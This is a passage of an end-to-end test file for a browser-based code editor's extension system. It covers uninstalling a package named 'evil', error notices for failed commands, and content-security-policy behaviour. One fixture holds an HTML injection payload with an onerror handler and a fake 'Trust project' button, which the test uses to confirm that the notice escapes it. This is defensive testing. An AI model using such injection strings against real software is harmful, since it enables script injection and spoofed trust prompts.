    expect(list).toContain("Evil URI: gh:zedapp/snippets Version: 1");
    const button = list.indexOf("URI: gh:evil/x") + 3;
    expect(list[button]).toBe("Commands: [Uninstall]      [Update]");
    await page.evaluate((row) => {
        const edit = window.zed!.getService("editor").getActiveEditor();
        edit.focus();
        edit.moveCursorTo(row, 12);
    }, button);
    await page.keyboard.press("Enter");
    await expect(page.locator("#dialog")).toContainText("Extension uninstalled!", { timeout: 15_000 });
    expect(await readConfig(page, "/user.json")).not.toContain("evil");
    const left = await page.evaluate(() => window.zed!.getService("configfs").listFiles());
    expect((left as string[]).filter((file) => file.includes("evil/x"))).toEqual([]);
    await reloadConfig(page);
    expect(await commands()).not.toContain("Evil:Run");
    expect(await running).toContain("The package was removed");
    // The package manager itself does not handle all its failures
    takeErrors(problems, /404|Error loading|^uncaught: $/);
});

test("the user is told when a command they ran fails", async ({ page, problems }) => {
    const logged: string[] = [];
    page.on("console", (message) => logged.push(message.text()));
    await openProject(page, "scratch:");
    await gotoFile(page, "/a.txt");
    const notices = page.locator("#data-notices > div");
    await writeFile(page, "configfs", "/serve.js", `module.exports = function() {
        var http = require("zed/http");
        return http.startServer("x", "User:Serve");
    };`);
    await writeUserConfig(page, `{ imports: ["/default.json"], commands: { "User:Serve": { scriptUrl: "/serve.js" } } }`);
    await runCommand(page, "User:Serve");
    await expect(notices).toContainText("The command \u201cUser:Serve\u201d did not work.");
    await expect(notices).toContainText("This needs a built-in web server, which is not available in the browser yet");
    // It does not take the keyboard
    await page.keyboard.insertText("typing goes on");
    expect((await activeSession(page)).value).toBe("typing goes on");
    await notices.locator("button").click();
    await expect(notices).toHaveCount(0);
    await page.locator("#editor0 .ace_content").click();

    // The reason is the extension's: quoted text of limited length
    await writeFile(page, "configfs", "/fail.js", `module.exports = function() {
        return Promise.reject("\\u201d\\n\\nTrust this project? <img src=x onerror=window.pwned=1><button>Trust project</button>" + Array(5000).join("x"));
    };`);
    await writeUserConfig(page, `{ imports: ["/default.json"], commands: { "User:Fail": { scriptUrl: "/fail.js" } },
        handlers: { check: ["User:Fail"], index: ["User:Fail"], complete: ["User:Fail"], preview: ["User:Fail"], change: ["User:Fail"] } }`);
    // As a handler of something that happens by itself: only in the console
    await page.keyboard.insertText(" and on");
    await expect.poll(() => logged.filter((line) => line.startsWith("Command User:Fail failed")).length, { timeout: 15_000 }).toBeGreaterThan(1);
    await page.waitForTimeout(500);
    await expect(notices).toHaveCount(0);

    await runCommand(page, "User:Fail");
    await expect(notices).toContainText("It reported: \u201c' Trust this project? <img");
    expect((await notices.locator("span").textContent())!.length).toBeLessThan(400);
    await expect(notices.locator("button")).toHaveText(["Dismiss"]);
    await expect(notices.locator("img")).toHaveCount(0);
    expect(await page.evaluate(() => (window as any).pwned)).toBeUndefined();
    // Each failure is in the console too, as an error
    expect(takeErrors(problems, /^Command User:(Serve|Fail) failed: /).length).toBeGreaterThan(2);
});

test("the project picker works under the content security policy", async ({ page }) => {
    await openPicker(page);
    // Nothing there runs extensions, so the frame is not even loaded
    await expect(page.locator("#extension-sandbox")).toHaveCount(0);
});
